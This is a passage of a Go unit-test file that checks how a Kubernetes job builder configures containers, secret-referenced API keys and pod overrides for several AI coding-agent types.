			Model: "gemini-2.5-pro",
		},
	}

	workspace := &kelos.WorkspaceSpec{
		Repo: "https://github.com/example/repo.git",
		Ref:  "main",
		SecretRef: &kelos.SecretReference{
			Name: "github-token",
		},
	}

	job, err := builder.Build(task, workspace, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	container := job.Spec.Template.Spec.Containers[0]

	// Should have workspace volume mount and working dir.
	if container.WorkingDir != WorkspaceMountPath+"/repo" {
		t.Errorf("Expected workingDir %q, got %q", WorkspaceMountPath+"/repo", container.WorkingDir)
	}
	if len(container.VolumeMounts) != 2 {
		t.Fatalf("Expected 2 volume mounts (workspace + github token), got %d", len(container.VolumeMounts))
	}

	// Should have GEMINI_API_KEY (not ANTHROPIC_API_KEY), KELOS_MODEL, GITHUB_TOKEN, GH_TOKEN, GH_CONFIG_DIR.
	envMap := map[string]string{}
	for _, env := range container.Env {
		if env.Value != "" {
			envMap[env.Name] = env.Value
		} else {
			envMap[env.Name] = "(from-secret)"
		}
	}
	for _, name := range []string{"KELOS_MODEL", "GEMINI_API_KEY", "GITHUB_TOKEN", "GH_TOKEN", "GH_CONFIG_DIR"} {
		if _, ok := envMap[name]; !ok {
			t.Errorf("Expected env var %q to be set", name)
		}
	}
	if envMap["GH_CONFIG_DIR"] != GHConfigDir {
		t.Errorf("GH_CONFIG_DIR value: expected %q, got %q", GHConfigDir, envMap["GH_CONFIG_DIR"])
	}
	if _, ok := envMap["ANTHROPIC_API_KEY"]; ok {
		t.Error("ANTHROPIC_API_KEY should not be set for gemini agent type")
	}
	if _, ok := envMap["CODEX_API_KEY"]; ok {
		t.Error("CODEX_API_KEY should not be set for gemini agent type")
	}

	// Verify init container and FSGroup.
	if len(job.Spec.Template.Spec.InitContainers) != 1 {
		t.Fatalf("Expected 1 init container, got %d", len(job.Spec.Template.Spec.InitContainers))
	}
	initContainer := job.Spec.Template.Spec.InitContainers[0]
	if initContainer.SecurityContext == nil || initContainer.SecurityContext.RunAsUser == nil {
		t.Fatal("Expected init container SecurityContext.RunAsUser to be set")
	}
	if *initContainer.SecurityContext.RunAsUser != AgentUID {
		t.Errorf("Expected RunAsUser %d, got %d", AgentUID, *initContainer.SecurityContext.RunAsUser)
	}
}

func TestBuildGeminiJob_OAuthCredentials(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-gemini-oauth",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeGemini,
			Prompt: "Review the code",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeOAuth,
				SecretRef: &kelos.SecretReference{Name: "gemini-oauth"},
			},
		},
	}

	job, err := builder.Build(task, nil, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	container := job.Spec.Template.Spec.Containers[0]

	// GEMINI_API_KEY should be set for gemini oauth.
	foundGeminiKey := false
	for _, env := range container.Env {
		if env.Name == "GEMINI_API_KEY" {
			foundGeminiKey = true
			if env.ValueFrom == nil || env.ValueFrom.SecretKeyRef == nil {
				t.Error("Expected GEMINI_API_KEY to reference a secret")
			} else {
				if env.ValueFrom.SecretKeyRef.Name != "gemini-oauth" {
					t.Errorf("Expected secret name %q, got %q", "gemini-oauth", env.ValueFrom.SecretKeyRef.Name)
				}
				if env.ValueFrom.SecretKeyRef.Key != "GEMINI_API_KEY" {
					t.Errorf("Expected secret key %q, got %q", "GEMINI_API_KEY", env.ValueFrom.SecretKeyRef.Key)
				}
			}
		}
		if env.Name == "CLAUDE_CODE_OAUTH_TOKEN" {
			t.Error("CLAUDE_CODE_OAUTH_TOKEN should not be set for gemini agent type")
		}
		if env.Name == "CODEX_API_KEY" {
			t.Error("CODEX_API_KEY should not be set for gemini agent type")
		}
	}
	if !foundGeminiKey {
		t.Error("Expected GEMINI_API_KEY env var to be set")
	}
}

func TestBuildOpenCodeJob_DefaultImage(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-opencode",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeOpenCode,
			Prompt: "Fix the bug",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "opencode-secret"},
			},
			Model: "anthropic/claude-sonnet-4-20250514",
		},
	}

	job, err := builder.Build(task, nil, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	container := job.Spec.Template.Spec.Containers[0]

	// Default opencode image should be used.
	if container.Image != OpenCodeImage {
		t.Errorf("Expected image %q, got %q", OpenCodeImage, container.Image)
	}

	// Container name should be the stable agent container name.
	if container.Name != kelos.AgentContainerName {
		t.Errorf("Expected container name %q, got %q", kelos.AgentContainerName, container.Name)
	}

	assertAgentProcessCommand(t, container.Command, "/kelos_entrypoint.sh", true)

	// Args should be just the prompt.
	if len(container.Args) != 1 || container.Args[0] != "Fix the bug" {
		t.Errorf("Expected args [Fix the bug], got %v", container.Args)
	}

	// KELOS_MODEL should be set.
	foundKelosModel := false
	for _, env := range container.Env {
		if env.Name == "KELOS_MODEL" {
			foundKelosModel = true
			if env.Value != "anthropic/claude-sonnet-4-20250514" {
				t.Errorf("KELOS_MODEL value: expected %q, got %q", "anthropic/claude-sonnet-4-20250514", env.Value)
			}
		}
	}
	if !foundKelosModel {
		t.Error("Expected KELOS_MODEL env var to be set")
	}

	// OPENCODE_API_KEY should be set (not ANTHROPIC_API_KEY, CODEX_API_KEY, or GEMINI_API_KEY).
	foundOpenCodeKey := false
	for _, env := range container.Env {
		if env.Name == "OPENCODE_API_KEY" {
			foundOpenCodeKey = true
			if env.ValueFrom == nil || env.ValueFrom.SecretKeyRef == nil {
				t.Error("Expected OPENCODE_API_KEY to reference a secret")
			} else {
				if env.ValueFrom.SecretKeyRef.Name != "opencode-secret" {
					t.Errorf("Expected secret name %q, got %q", "opencode-secret", env.ValueFrom.SecretKeyRef.Name)
				}
				if env.ValueFrom.SecretKeyRef.Key != "OPENCODE_API_KEY" {
					t.Errorf("Expected secret key %q, got %q", "OPENCODE_API_KEY", env.ValueFrom.SecretKeyRef.Key)
				}
			}
		}
		if env.Name == "ANTHROPIC_API_KEY" {
			t.Error("ANTHROPIC_API_KEY should not be set for opencode agent type")
		}
		if env.Name == "CODEX_API_KEY" {
			t.Error("CODEX_API_KEY should not be set for opencode agent type")
		}
		if env.Name == "GEMINI_API_KEY" {
			t.Error("GEMINI_API_KEY should not be set for opencode agent type")
		}
	}
	if !foundOpenCodeKey {
		t.Error("Expected OPENCODE_API_KEY env var to be set")
	}
}

func TestBuildOpenCodeJob_CustomImage(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-opencode-custom",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeOpenCode,
			Prompt: "Refactor the module",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "opencode-secret"},
			},
			Image: "my-opencode:v2",
		},
	}

	job, err := builder.Build(task, nil, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	container := job.Spec.Template.Spec.Containers[0]

	// Custom image should be used.
	if container.Image != "my-opencode:v2" {
		t.Errorf("Expected image %q, got %q", "my-opencode:v2", container.Image)
	}

	assertAgentProcessCommand(t, container.Command, "/kelos_entrypoint.sh", false)
}

func TestBuildOpenCodeJob_WithWorkspace(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-opencode-ws",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeOpenCode,
			Prompt: "Fix the code",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "opencode-secret"},
			},
			Model: "anthropic/claude-sonnet-4-20250514",
		},
	}

	workspace := &kelos.WorkspaceSpec{
		Repo: "https://github.com/example/repo.git",
		Ref:  "main",
		SecretRef: &kelos.SecretReference{
			Name: "github-token",
		},
	}

	job, err := builder.Build(task, workspace, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	container := job.Spec.Template.Spec.Containers[0]

	// Should have workspace volume mount and working dir.
	if container.WorkingDir != WorkspaceMountPath+"/repo" {
		t.Errorf("Expected workingDir %q, got %q", WorkspaceMountPath+"/repo", container.WorkingDir)
	}
	if len(container.VolumeMounts) != 2 {
		t.Fatalf("Expected 2 volume mounts (workspace + github token), got %d", len(container.VolumeMounts))
	}

	// Should have OPENCODE_API_KEY (not ANTHROPIC_API_KEY), KELOS_MODEL, GITHUB_TOKEN, GH_TOKEN, GH_CONFIG_DIR.
	envMap := map[string]string{}
	for _, env := range container.Env {
		if env.Value != "" {
			envMap[env.Name] = env.Value
		} else {
			envMap[env.Name] = "(from-secret)"
		}
	}
	for _, name := range []string{"KELOS_MODEL", "OPENCODE_API_KEY", "GITHUB_TOKEN", "GH_TOKEN", "GH_CONFIG_DIR"} {
		if _, ok := envMap[name]; !ok {
			t.Errorf("Expected env var %q to be set", name)
		}
	}
	if envMap["GH_CONFIG_DIR"] != GHConfigDir {
		t.Errorf("GH_CONFIG_DIR value: expected %q, got %q", GHConfigDir, envMap["GH_CONFIG_DIR"])
	}
	if _, ok := envMap["ANTHROPIC_API_KEY"]; ok {
		t.Error("ANTHROPIC_API_KEY should not be set for opencode agent type")
	}
	if _, ok := envMap["CODEX_API_KEY"]; ok {
		t.Error("CODEX_API_KEY should not be set for opencode agent type")
	}
	if _, ok := envMap["GEMINI_API_KEY"]; ok {
		t.Error("GEMINI_API_KEY should not be set for opencode agent type")
	}

	// Verify init container and FSGroup.
	if len(job.Spec.Template.Spec.InitContainers) != 1 {
		t.Fatalf("Expected 1 init container, got %d", len(job.Spec.Template.Spec.InitContainers))
	}
	initContainer := job.Spec.Template.Spec.InitContainers[0]
	if initContainer.SecurityContext == nil || initContainer.SecurityContext.RunAsUser == nil {
		t.Fatal("Expected init container SecurityContext.RunAsUser to be set")
	}
	if *initContainer.SecurityContext.RunAsUser != AgentUID {
		t.Errorf("Expected RunAsUser %d, got %d", AgentUID, *initContainer.SecurityContext.RunAsUser)
	}
}

func TestBuildOpenCodeJob_OAuthCredentials(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-opencode-oauth",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeOpenCode,
			Prompt: "Review the code",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeOAuth,
				SecretRef: &kelos.SecretReference{Name: "opencode-oauth"},
			},
		},
	}

	job, err := builder.Build(task, nil, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	container := job.Spec.Template.Spec.Containers[0]

	// OPENCODE_API_KEY should be set for opencode oauth.
	foundOpenCodeKey := false
	for _, env := range container.Env {
		if env.Name == "OPENCODE_API_KEY" {
			foundOpenCodeKey = true
			if env.ValueFrom == nil || env.ValueFrom.SecretKeyRef == nil {
				t.Error("Expected OPENCODE_API_KEY to reference a secret")
			} else {
				if env.ValueFrom.SecretKeyRef.Name != "opencode-oauth" {
					t.Errorf("Expected secret name %q, got %q", "opencode-oauth", env.ValueFrom.SecretKeyRef.Name)
				}
				if env.ValueFrom.SecretKeyRef.Key != "OPENCODE_API_KEY" {
					t.Errorf("Expected secret key %q, got %q", "OPENCODE_API_KEY", env.ValueFrom.SecretKeyRef.Key)
				}
			}
		}
		if env.Name == "CLAUDE_CODE_OAUTH_TOKEN" {
			t.Error("CLAUDE_CODE_OAUTH_TOKEN should not be set for opencode agent type")
		}
		if env.Name == "CODEX_API_KEY" {
			t.Error("CODEX_API_KEY should not be set for opencode agent type")
		}
		if env.Name == "GEMINI_API_KEY" {
			t.Error("GEMINI_API_KEY should not be set for opencode agent type")
		}
	}
	if !foundOpenCodeKey {
		t.Error("Expected OPENCODE_API_KEY env var to be set")
	}
}

func TestBuildCopilotJob(t *testing.T) {
	for _, credential := range []kelos.CredentialType{kelos.CredentialTypeAPIKey, kelos.CredentialTypeOAuth} {
		t.Run(string(credential), func(t *testing.T) {
			task := &kelos.Task{
				ObjectMeta: metav1.ObjectMeta{Name: "review", Namespace: "default"},
				Spec: kelos.TaskSpec{Worker: &kelos.WorkerSpec{
					Type:        "copilot",
					Model:       "test-model",
					Effort:      "high",
					Credentials: &kelos.Credentials{Type: credential, SecretRef: &kelos.SecretReference{Name: "copilot-auth"}},
				}},
			}
			ws := &kelos.WorkspaceSpec{Repo: "https://github.com/org/repo", SecretRef: &kelos.SecretReference{Name: "repo-auth"}}
			job, err := NewJobBuilder().Build(task, ws, nil, "review")
			if err != nil {
				t.Fatal(err)
			}
			agent := job.Spec.Template.Spec.Containers[0]
			if agent.Image != "ghcr.io/kelos-dev/copilot:latest" {
				t.Errorf("agent image = %q", agent.Image)
			}
			assertAgentProcessCommand(t, agent.Command, "/kelos_entrypoint.sh", true)
			for name, want := range map[string]string{"KELOS_AGENT_TYPE": "copilot", "KELOS_MODEL": "test-model", "KELOS_EFFORT": "high"} {
				if got := envValue(agent.Env, name); got != want {
					t.Errorf("%s = %q, want %q", name, got, want)
				}
			}
			secrets := map[string]string{}
			for _, env := range agent.Env {
				if env.ValueFrom != nil && env.ValueFrom.SecretKeyRef != nil {
					ref := env.ValueFrom.SecretKeyRef
					secrets[env.Name] = ref.Name + "/" + ref.Key
				}
			}
			want := map[string]string{
				"COPILOT_GITHUB_TOKEN": "copilot-auth/COPILOT_GITHUB_TOKEN",
				"GH_TOKEN":             "repo-auth/GITHUB_TOKEN",
				"GITHUB_TOKEN":         "repo-auth/GITHUB_TOKEN",
			}
			if !reflect.DeepEqual(secrets, want) {
				t.Errorf("secret references = %v, want %v", secrets, want)
			}
		})
	}
}

func TestBuildCursorJob_DefaultImage(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-cursor",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeCursor,
			Prompt: "Fix the bug",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "cursor-secret"},
			},
			Model: "claude-sonnet-4-20250514",
		},
	}

	job, err := builder.Build(task, nil, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	container := job.Spec.Template.Spec.Containers[0]

	if container.Image != CursorImage {
		t.Errorf("Expected image %q, got %q", CursorImage, container.Image)
	}

	// Container name should be the stable agent container name.
	if container.Name != kelos.AgentContainerName {
		t.Errorf("Expected container name %q, got %q", kelos.AgentContainerName, container.Name)
	}

	assertAgentProcessCommand(t, container.Command, "/kelos_entrypoint.sh", true)

	if len(container.Args) != 1 || container.Args[0] != "Fix the bug" {
		t.Errorf("Expected args [Fix the bug], got %v", container.Args)
	}

	foundKelosModel := false
	foundCursorKey := false
	for _, env := range container.Env {
		if env.Name == "KELOS_MODEL" {
			foundKelosModel = true
			if env.Value != "claude-sonnet-4-20250514" {
				t.Errorf("KELOS_MODEL value: expected %q, got %q", "claude-sonnet-4-20250514", env.Value)
			}
		}
		if env.Name == "CURSOR_API_KEY" {
			foundCursorKey = true
			if env.ValueFrom == nil || env.ValueFrom.SecretKeyRef == nil {
				t.Error("Expected CURSOR_API_KEY to reference a secret")
			} else {
				if env.ValueFrom.SecretKeyRef.Name != "cursor-secret" {
					t.Errorf("Expected secret name %q, got %q", "cursor-secret", env.ValueFrom.SecretKeyRef.Name)
				}
				if env.ValueFrom.SecretKeyRef.Key != "CURSOR_API_KEY" {
					t.Errorf("Expected secret key %q, got %q", "CURSOR_API_KEY", env.ValueFrom.SecretKeyRef.Key)
				}
			}
		}
		if env.Name == "ANTHROPIC_API_KEY" {
			t.Error("ANTHROPIC_API_KEY should not be set for cursor agent type")
		}
		if env.Name == "CODEX_API_KEY" {
			t.Error("CODEX_API_KEY should not be set for cursor agent type")
		}
		if env.Name == "GEMINI_API_KEY" {
			t.Error("GEMINI_API_KEY should not be set for cursor agent type")
		}
		if env.Name == "OPENCODE_API_KEY" {
			t.Error("OPENCODE_API_KEY should not be set for cursor agent type")
		}
	}
	if !foundKelosModel {
		t.Error("Expected KELOS_MODEL env var to be set")
	}
	if !foundCursorKey {
		t.Error("Expected CURSOR_API_KEY env var to be set")
	}
}

func TestBuildCursorJob_CustomImage(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-cursor-custom",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeCursor,
			Prompt: "Refactor the module",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "cursor-secret"},
			},
			Image: "my-cursor:v2",
		},
	}

	job, err := builder.Build(task, nil, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	container := job.Spec.Template.Spec.Containers[0]

	if container.Image != "my-cursor:v2" {
		t.Errorf("Expected image %q, got %q", "my-cursor:v2", container.Image)
	}

	assertAgentProcessCommand(t, container.Command, "/kelos_entrypoint.sh", false)
}

func TestBuildCursorJob_OAuthCredentials(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-cursor-oauth",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeCursor,
			Prompt: "Review the code",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeOAuth,
				SecretRef: &kelos.SecretReference{Name: "cursor-oauth"},
			},
		},
	}

	job, err := builder.Build(task, nil, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	container := job.Spec.Template.Spec.Containers[0]

	foundCursorKey := false
	for _, env := range container.Env {
		if env.Name == "CURSOR_API_KEY" {
			foundCursorKey = true
			if env.ValueFrom == nil || env.ValueFrom.SecretKeyRef == nil {
				t.Error("Expected CURSOR_API_KEY to reference a secret")
			} else {
				if env.ValueFrom.SecretKeyRef.Name != "cursor-oauth" {
					t.Errorf("Expected secret name %q, got %q", "cursor-oauth", env.ValueFrom.SecretKeyRef.Name)
				}
				if env.ValueFrom.SecretKeyRef.Key != "CURSOR_API_KEY" {
					t.Errorf("Expected secret key %q, got %q", "CURSOR_API_KEY", env.ValueFrom.SecretKeyRef.Key)
				}
			}
		}
		if env.Name == "CLAUDE_CODE_OAUTH_TOKEN" {
			t.Error("CLAUDE_CODE_OAUTH_TOKEN should not be set for cursor agent type")
		}
		if env.Name == "ANTHROPIC_API_KEY" {
			t.Error("ANTHROPIC_API_KEY should not be set for cursor agent type")
		}
		if env.Name == "CODEX_API_KEY" {
			t.Error("CODEX_API_KEY should not be set for cursor agent type")
		}
		if env.Name == "GEMINI_API_KEY" {
			t.Error("GEMINI_API_KEY should not be set for cursor agent type")
		}
		if env.Name == "OPENCODE_API_KEY" {
			t.Error("OPENCODE_API_KEY should not be set for cursor agent type")
		}
	}
	if !foundCursorKey {
		t.Error("Expected CURSOR_API_KEY env var to be set")
	}
}

func TestBuildClaudeCodeJob_UnsupportedType(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-unsupported",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   "unsupported-agent",
			Prompt: "Hello",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
		},
	}

	_, err := builder.Build(task, nil, nil, task.Spec.Prompt)
	if err == nil {
		t.Fatal("Expected error for unsupported agent type, got nil")
	}
}

func int64Ptr(v int64) *int64 { return &v }

func TestBuildJob_PodOverridesResources(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-resources",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Fix issue",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
			PodOverrides: &kelos.PodOverrides{
				Resources: &corev1.ResourceRequirements{
					Requests: corev1.ResourceList{
						corev1.ResourceMemory: resource.MustParse("512Mi"),
						corev1.ResourceCPU:    resource.MustParse("500m"),
					},
					Limits: corev1.ResourceList{
						corev1.ResourceMemory: resource.MustParse("2Gi"),
						corev1.ResourceCPU:    resource.MustParse("2"),
					},
				},
			},
		},
	}

	job, err := builder.Build(task, nil, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	container := job.Spec.Template.Spec.Containers[0]

	memReq := container.Resources.Requests[corev1.ResourceMemory]
	if memReq.String() != "512Mi" {
		t.Errorf("Expected memory request 512Mi, got %s", memReq.String())
	}
	cpuReq := container.Resources.Requests[corev1.ResourceCPU]
	if cpuReq.String() != "500m" {
		t.Errorf("Expected CPU request 500m, got %s", cpuReq.String())
	}
	memLimit := container.Resources.Limits[corev1.ResourceMemory]
	if memLimit.String() != "2Gi" {
		t.Errorf("Expected memory limit 2Gi, got %s", memLimit.String())
	}
	cpuLimit := container.Resources.Limits[corev1.ResourceCPU]
	if cpuLimit.String() != "2" {
		t.Errorf("Expected CPU limit 2, got %s", cpuLimit.String())
	}
}

func TestBuildJob_PodOverridesActiveDeadlineSeconds(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-deadline",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Fix issue",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
			PodOverrides: &kelos.PodOverrides{
				ActiveDeadlineSeconds: int64Ptr(1800),
			},
		},
	}

	job, err := builder.Build(task, nil, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	if job.Spec.ActiveDeadlineSeconds == nil {
		t.Fatal("Expected ActiveDeadlineSeconds to be set")
	}
	if *job.Spec.ActiveDeadlineSeconds != 1800 {
		t.Errorf("Expected ActiveDeadlineSeconds 1800, got %d", *job.Spec.ActiveDeadlineSeconds)
	}
}

func TestBuildJob_PodOverridesEnv(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-env",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Fix issue",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
			Model: "claude-sonnet-4-20250514",
			PodOverrides: &kelos.PodOverrides{
				Env: []corev1.EnvVar{
					{Name: "HTTP_PROXY", Value: "http://proxy:8080"},
					{Name: "NO_PROXY", Value: "localhost"},
				},
			},
		},
	}

	job, err := builder.Build(task, nil, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	container := job.Spec.Template.Spec.Containers[0]
	envMap := map[string]string{}
	for _, env := range container.Env {
		if env.Value != "" {
			envMap[env.Name] = env.Value
		}
	}

	// User env vars should be present.
	if envMap["HTTP_PROXY"] != "http://proxy:8080" {
		t.Errorf("Expected HTTP_PROXY=http://proxy:8080, got %q", envMap["HTTP_PROXY"])
	}
	if envMap["NO_PROXY"] != "localhost" {
		t.Errorf("Expected NO_PROXY=localhost, got %q", envMap["NO_PROXY"])
	}

	// Built-in env vars should still be present.
	if envMap["KELOS_MODEL"] != "claude-sonnet-4-20250514" {
		t.Errorf("Expected KELOS_MODEL to still be set, got %q", envMap["KELOS_MODEL"])
	}
}

func TestBuildJob_PodOverridesEnvBuiltinPrecedence(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-env-precedence",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Fix issue",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
			Model: "claude-sonnet-4-20250514",
			PodOverrides: &kelos.PodOverrides{
				Env: []corev1.EnvVar{
					// Attempt to override a built-in env var.
					{Name: "KELOS_MODEL", Value: "should-not-take-effect"},
				},
			},
		},
	}

	job, err := builder.Build(task, nil, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	container := job.Spec.Template.Spec.Containers[0]

	// User env vars that collide with built-in names should be filtered out
	// so that built-in vars always take precedence.
	var kelosModelCount int
	for _, e := range container.Env {
		if e.Name == "KELOS_MODEL" {
			kelosModelCount++
			if e.Value != "claude-sonnet-4-20250514" {
				t.Errorf("Expected KELOS_MODEL value %q, got %q", "claude-sonnet-4-20250514", e.Value)
			}
		}
	}
	if kelosModelCount != 1 {
		t.Errorf("Expected exactly 1 KELOS_MODEL env var, got %d", kelosModelCount)
	}
}

func TestBuildJob_PodOverridesNodeSelector(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-node-selector",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Fix issue",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
			PodOverrides: &kelos.PodOverrides{
				NodeSelector: map[string]string{
					"workload-type": "ai-agent",
					"gpu":           "true",
				},
			},
		},
	}

	job, err := builder.Build(task, nil, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	ns := job.Spec.Template.Spec.NodeSelector
	if ns == nil {
		t.Fatal("Expected NodeSelector to be set")
	}
	if ns["workload-type"] != "ai-agent" {
		t.Errorf("Expected nodeSelector workload-type=ai-agent, got %q", ns["workload-type"])
	}
	if ns["gpu"] != "true" {
		t.Errorf("Expected nodeSelector gpu=true, got %q", ns["gpu"])
	}
}

func TestBuildJob_PodOverridesTolerations(t *testing.T) {
	builder := NewJobBuilder()
	tolerations := []corev1.Toleration{
		{
			Key:      "dedicated",
			Operator: corev1.TolerationOpEqual,
			Value:    "ai-agents",
			Effect:   corev1.TaintEffectNoSchedule,
		},
		{
			Key:      "gpu",
			Operator: corev1.TolerationOpExists,
			Effect:   corev1.TaintEffectNoSchedule,
		},
	}
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-tolerations",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Fix issue",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
			PodOverrides: &kelos.PodOverrides{
				Tolerations: tolerations,
			},
		},
	}

	job, err := builder.Build(task, nil, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	got := job.Spec.Template.Spec.Tolerations
	if len(got) != len(tolerations) {
		t.Fatalf("Expected %d tolerations, got %d", len(tolerations), len(got))
	}
	for i, want := range tolerations {
		if got[i].Key != want.Key || got[i].Operator != want.Operator ||
			got[i].Value != want.Value || got[i].Effect != want.Effect {
			t.Errorf("Toleration[%d] = %+v, want %+v", i, got[i], want)
		}
	}
}

func TestBuildJob_PodOverridesAffinity(t *testing.T) {
	builder := NewJobBuilder()
	affinity := &corev1.Affinity{
		PodAntiAffinity: &corev1.PodAntiAffinity{
			PreferredDuringSchedulingIgnoredDuringExecution: []corev1.WeightedPodAffinityTerm{
				{
					Weight: 100,
					PodAffinityTerm: corev1.PodAffinityTerm{
						LabelSelector: &metav1.LabelSelector{
							MatchLabels: map[string]string{
								"kelos.dev/component": "task",
							},
						},
						TopologyKey: "kubernetes.io/hostname",
					},
				},
			},
		},
	}
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-affinity",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Fix issue",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
			PodOverrides: &kelos.PodOverrides{
				Affinity: affinity,
			},
		},
	}

	job, err := builder.Build(task, nil, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	got := job.Spec.Template.Spec.Affinity
	if got == nil {
		t.Fatal("Expected Affinity to be set")
	}
	if got.PodAntiAffinity == nil {
		t.Fatal("Expected PodAntiAffinity to be set")
	}
	terms := got.PodAntiAffinity.PreferredDuringSchedulingIgnoredDuringExecution
	if len(terms) != 1 {
		t.Fatalf("Expected 1 weighted pod-anti-affinity term, got %d", len(terms))
	}
	if terms[0].Weight != 100 {
		t.Errorf("Expected weight 100, got %d", terms[0].Weight)
	}
